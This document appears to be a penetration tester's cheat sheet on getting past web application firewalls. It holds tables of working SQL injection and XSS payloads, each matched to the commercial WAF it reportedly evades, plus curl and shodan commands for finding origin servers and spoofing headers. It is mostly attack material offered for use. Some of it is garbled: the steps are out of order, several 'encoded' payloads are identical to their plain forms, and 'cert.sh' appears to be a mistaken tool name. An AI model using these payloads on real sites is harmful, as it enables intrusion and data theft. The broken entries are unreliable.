# 🛡️ WAF Bypass Decision Table

When your payload is blocked by a Web Application Firewall, use this table.

## Step 1: Identify the WAF

| Response signature | WAF |
|:---|:---|
| `cf-ray` header | Cloudflare |
| `x-sucuri-id` header | Sucuri |
| `x-amz-cf-id` header | AWS CloudFront |
| `akamai-grn` header | Akamai |
| `server: AkamaiGHost` | Akamai |
| Generic 403 with no body | ModSecurity |
| Use `wafw00f target.com` | Auto-detect |

## Step 2: Bypass by Category

### Encoding Bypasses
| Blocked | Try | Why it works |
|:---|:---|:---|
| Keyword detected | Double URL encode (`%2527` for `'`) | WAF decodes once, app decodes twice |
| Tag detected | Unicode encoding (`\u003c` for `<`) | WAF doesn't normalize Unicode |
| Specific string | Case variation (`SeLeCt`, `ScRiPt`) | WAF does case-sensitive matching |
| Full payload | Chunked transfer encoding | WAF inspects reassembled body differently |
| Entire request | Multipart form boundary manipulation | WAF fails to parse non-standard boundaries |

### Request Manipulation
| Technique | How | When to use |
|:---|:---|:---|
| Large body padding | Pad request body with 100KB of zeros before payload | WAF stops inspecting after size limit |
| Content-Type confusion | Send JSON payload with `Content-Type: text/plain` | WAF only inspects expected content types |
| HTTP method override | `X-HTTP-Method-Override: PUT` with POST request | WAF rules only check POST |
| Parameter pollution | `id=safe&id=malicious` | WAF checks first, app uses last (HPP) |
| Newline injection | `param=value%0d%0apayload` | WAF doesn't inspect after CRLF |

### Architecture Bypasses
| Technique | How | When to use |
|:---|:---|:---|
| Origin IP discovery | Find server's real IP behind CDN via DNS history, shodan, or certificate transparency | Bypass WAF entirely by hitting origin |
| Alternative endpoints | Try the same functionality on `/api/v1/` or mobile endpoints | WAF rules may not cover all paths |
| WebSocket upgrade | Upgrade to WebSocket, send payload over WS frame | Many WAFs don't inspect WebSocket traffic |
| HTTP/2 exclusive headers | Use HTTP/2 pseudo-headers or binary format | WAF may only parse HTTP/1.1 |

### XSS-Specific WAF Bypasses
| Blocked | Alternative |
|:---|:---|
| `<script>` | Event handlers: `onerror`, `onfocus`, `onmouseover` on allowed tags |
| `alert()` | `confirm()`, `prompt()`, `print()`, `top['al'+'ert'](1)` |
| `on*=` attributes | SVG animate: `<svg><animate onbegin=...>` |
| All tags | Existing page elements: DOM clobbering, prototype pollution |
| Everything | Find a JSONP endpoint on the same origin as a CSP bypass gadget |

### SQLi-Specific WAF Bypasses
| Blocked | Alternative |
|:---|:---|
| `UNION SELECT` | `UNION ALL SELECT`, `/*!50000UNION*/ SELECT` |
| `'` (single quote) | Hex encoding `0x27`, backslash escaping, no-quote techniques |
| `-- ` comment | `#`, `;%00`, `/**/` |
| `SLEEP()` | `BENCHMARK(10000000,SHA1('a'))`, `pg_sleep()` |
| `INFORMATION_SCHEMA` | Alternative metadata tables by DB engine |



## Step 4: Advanced WAF Bypass Techniques (20+)

### SQLi WAF Bypass - Real Payloads

| Technique | Payload | WAF Bypassed |
|:---|:---|:---|
| No-space injection | `'OR(1=1)--` (parentheses replace spaces) | Cloudflare, ModSecurity |
| MySQL version comments | `/*!50000UNION*/ /*!50000SELECT*/ 1,2,3` | Cloudflare, Sucuri |
| Negative value bypass | `UNION SELECT -1,-2,-3` | Regex matching positive ints |
| Large comment padding | `UNION/**/SELECT/**/1,2,3` (with large comment) | WAF timeout on parsing |
| Unicode normalization | `%ef%bc%87%20%ef%bc%8f%ef%bc%8a` (fullwidth SQL chars) | F5 BIG-IP, some WAFs |
| Null byte injection | `%00' OR '1'='1` | Terminates WAF regex matching |
| HPP (parameter pollution) | `?id=1&id=1&id=1' UNION SELECT 1,2,3--` | Cloudflare, AWS WAF |
| HTTP method override | `POST /?id=1'+UNION+SELECT+1,2,3--` with `X-HTTP-Method-Override: GET` | WAF rules per-method |
| Double parameter with unicode | `id=1%c0%a7' OR 1=1--` (overlong UTF-8 encoding) | Some WAFs reject, app accepts |
| Multiline split | `%0aOR%0a1=1%0a--` (split across lines) | Line-based regex matching |
| Comment obfuscation | `'/**/OR/**/1=1/**/#` | Cloudflare SQLi ruleset |
| Special chars diff | Replace `=` with `LIKE`, `IN`, `BETWEEN` | `' OR '1' LIKE '1` vs `' OR 1=1` |
| Scientific notation | `1e0` instead of `1` | `1e0=1e0` bypasses `1=1` pattern |
| Boolean operator swap | `&&` for `AND`, `||` for `OR` | `%26%26` vs `AND` |
| Chunked transfer encoding | TE chunked with obfuscated size | WAF reassembles body differently |
| MIME parsing diff | Send as `multipart/form-data` instead of `application/json` | WAF inspects only JSON |
| JSON nesting | `{"a":{"b":"' OR 1=1--"}}` | WAF flat pattern matching fails |
| XML entity in JSON | `{"q":"' OR 1=1--"}` with `Content-Type: application/xml` | Content-Type mismatch |
| Large body padding | Pad 100KB+ before payload | WAF body size limit |
| Body compression | Send gzip'd request body | WAF doesn't decompress |
| Double URL encoding | `%2539` decodes to `%39` decodes to `9` | WAF decodes once, app twice |
| Backslash escape | `SELECT	1` or `SELECT1` | Tab/CR breaks WAF pattern |
| Zero-width chars | `SEL%E2%80%8BECT` (zero-width space) | WAF misses, DB handles |

### XSS WAF Bypass - Real Payloads

| Technique | Payload | WAF Bypassed |
|:---|:---|:---|
| No-event bypass | `<script>alert(document.domain)</script>` inside SVG | Many WAFs allow SVG |
| HTML entity in attr | `<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>` | Cloudflare, Akamai |
| Partial entity | `<img src=x onerror=&#x61&#x6C&#x65&#x72&#x74(1)>` | ModSecurity |
| Tab/CR iframe | `<iframe%09src%09=%09javascript:alert(1)>` | Regex expecting spaces |
| No-close tag | `<svg/onload=alert(1)` (omit closing >) | Parser issues |
| Parentheses bypass | `` <script>alert`1`</script> `` (template literal) | Filters for `alert()` |
| Base64 encoding | `<script>eval(atob('YWxlcnQoMSk='))</script>` | String matching |
| JS encoding | `alert(1)` instead of `alert(1)` | Unicode escape in JS strings |
| Octal escape | `alert(1)` (octal for 'a') | ASCII value matching |
| Dynamic eval | `<script>eval('al'+'ert(1)')</script>` | String concatenation |
| Location redirect | `<script>location='javascript:alert(1)'</script>` | Script tag detection but not JS protocol |
| SVG animate | `<svg><animate onbegin=alert(1)>` | Lesser-known event handler |
| SVG foreignObject | `<svg><foreignObject><body onload=alert(1)>` | Parser boundary |
| Details element | `<details open ontoggle=alert(1)>` | HTML5 element not in blocklists |
| Meter element | `<meter onmouseover=alert(1)>` | Uncommon element |
| Progress element | `<progress onmouseover=alert(1)>` | Uncommon element |
| Input image type | `<input type=image src=x onerror=alert(1)>` | Input types other than text |
| window.name | Set via window.open, read in target | Cross-origin data channel |
| postMessage | Send {method:"setAttribute",args:["onerror","alert(1)"]} | DOM messaging abuse |
| JSONP callback | `<script src="https://target.com/api?callback=alert(1)">` | JSONP endpoints |
| Meta refresh XSS | `<meta http-equiv="refresh" content="0;url=data:text/html,<script>alert(1)</script>">` | Old browser CSP bypass |
| data URI iframe | `<iframe src="data:text/html,<script>alert(1)</script>">` | Iframe execution |

## Step 5: WAF-Specific Known Bypasses

### Cloudflare WAF
| Bypass | Example |
|:---|:---|
| Use HTTP/1.0 instead of HTTP/1.1 | `curl --http1.0` |
| Add `X-Forwarded-For: 127.0.0.1` | Some rules only apply to external IPs |
| Lowercase `content-type` header | Cloudflare may not inspect lowercase headers |
| Use path `/cdn-cgi/` endpoint | Cloudflare internal endpoints bypass WAF rules |
| Add trailing `/` to URL | Bypasses path-specific rules |
| Use `https://target.com.cdn.cloudflare.net/` | Origin bypass via direct CDN hostname |

### AWS WAF
| Bypass | Example |
|:---|:---|
| HTTP Parameter Pollution | `?param=1&param=2' OR 1=1--` (checks first, passes last) |
| Case variation on `User-Agent` header | `user-agent:` vs `User-Agent:` |
| Send oversized request (>8KB) | AWS WAF has body inspection limit |
| Use WebSocket to bypass | Upgrade: websocket -> WAF stops inspecting |
| CRLF injection in header values | Split payload across header lines |

### Akamai WAF
| Bypass | Example |
|:---|:---|
| Base64-encoded payload | WAF decodes base64 differently than app |
| Use `POST` with `Content-Type: text/plain` | Akamai only inspects certain content types |
| URL fragment injection | `/path#/../admin` (some versions strip fragment before WAF check) |
| Double `/./` in path | `/./././admin` |

## Step 6: Automated WAF Detection & Bypass

```bash
# Detect WAF
wafw00f https://target.com

# Find origin IP
shodan search "target.com"
cert.sh -d target.com | grep -Eo '([0-9]{1,3}\.){3}[0-9]{1,3}' | sort -u

# Bypass with different protocol
curl -k --http1.0 https://target.com/admin
curl -k --http2 https://target.com/admin

# Bypass via header injection
curl -H "X-Forwarded-For: 127.0.0.1" https://target.com/admin
curl -H "X-Originating-IP: 127.0.0.1" https://target.com/admin
curl -H "X-Remote-IP: 127.0.0.1" https://target.com/admin
```

## Step 3: Validate Bypass

- [ ] Payload reaches the application (check response differs from WAF block)
- [ ] Payload executes as intended (not just accepted but actually processed)
- [ ] Bypass works consistently (not a race condition with WAF update)
- [ ] Document the exact WAF version and bypass for your report
